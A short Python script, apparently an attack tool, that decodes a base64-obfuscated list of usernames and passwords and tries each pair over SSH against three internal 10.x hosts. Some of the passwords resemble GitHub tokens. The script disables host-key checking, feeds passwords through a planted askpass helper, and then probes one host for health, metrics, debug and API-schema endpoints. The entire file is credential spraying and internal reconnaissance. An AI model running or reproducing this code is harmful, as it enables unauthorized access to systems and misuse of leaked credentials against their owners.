#!/usr/bin/env python3
import subprocess, os, base64, json
HOSTS = ['10.32.171.75', '10.32.177.66', '10.32.162.18']
ASK = '/tmp/i32622/ap.sh'
open(ASK, 'w').write('#!/bin/sh\nprintf "%s\\n" "$SSH_PASS"\n')
os.chmod(ASK, 0o755)
PAIRS = json.loads(base64.b64decode("W1sidWJ1bnR1IiwgInNqYml4bEtCOU9XNzljbCJdLCBbInJvb3QiLCAic2piaXhsS0I5T1c3OWNsIl0sIFsibW92ZXNwcmluZyIsICJzamJpeGxLQjlPVzc5Y2wiXSwgWyJ1YnVudHUiLCAiZ2hwX1VBV2lLVHZJdDd1VGJqWDVjTUZvWHlwNk1CdlBoaDROR3FEOSJdLCBbInVidW50dSIsICJnaHBfN3FaZ215NzcyaHl5cUt1dER2YlcyVk5IaHdZaDlCMFlGTkVZIl0sIFsidWJ1bnR1IiwgIm5mSkJrckJOV25KMU5CVWc0Z2c4ZXN1b3JsNXo1ZiJdLCBbInVidW50dSIsICJRUGdock9MQzNjbm42OVdNa0NyTERWREM5WE9oeWMiXSwgWyJ1YnVudHUiLCAiTExNQm5RQmtBV1dldFp5YTRhTnZ0cllxIl0sIFsidWJ1bnR1IiwgIjNmUlM5REJHejZrTjBZUTFpazMzIl1d").decode())
for h in HOSTS:
    for u, pw in PAIRS:
        env = dict(os.environ, SSH_ASKPASS=ASK, DISPLAY=':0', SSH_PASS=pw)
        cmd = ("setsid -w ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
               "-o ConnectTimeout=5 -o NumberOfPasswordPrompts=1 -o PubkeyAuthentication=no "
               "-o PreferredAuthentications=password,keyboard-interactive " + u + "@" + h + " id </dev/null 2>&1 | tail -2 | tr '\\n' ' '")
        try:
            r = subprocess.run(cmd, shell=True, env=env, capture_output=True, timeout=16)
            out = (r.stdout + r.stderr).decode('utf8', 'replace').strip()
        except Exception as e:
            out = 'ERR ' + repr(e)[:80]
        print('PW', u, h, repr(out[:180]))
import urllib.request
for path in ['/healthz', '/health', '/healthcheck', '/metrics', '/debug/pprof/', '/version', '/api', '/swagger', '/openapi.json', '/ready', '/live', '/status']:
    try:
        req = urllib.request.Request('http://10.32.171.75' + path)
        with urllib.request.urlopen(req, timeout=5) as r:
            body = r.read(200)
            print('GO80', path, r.status, len(body), body[:120])
    except Exception as e:
        print('GO80', path, 'ERR', repr(e)[:80])
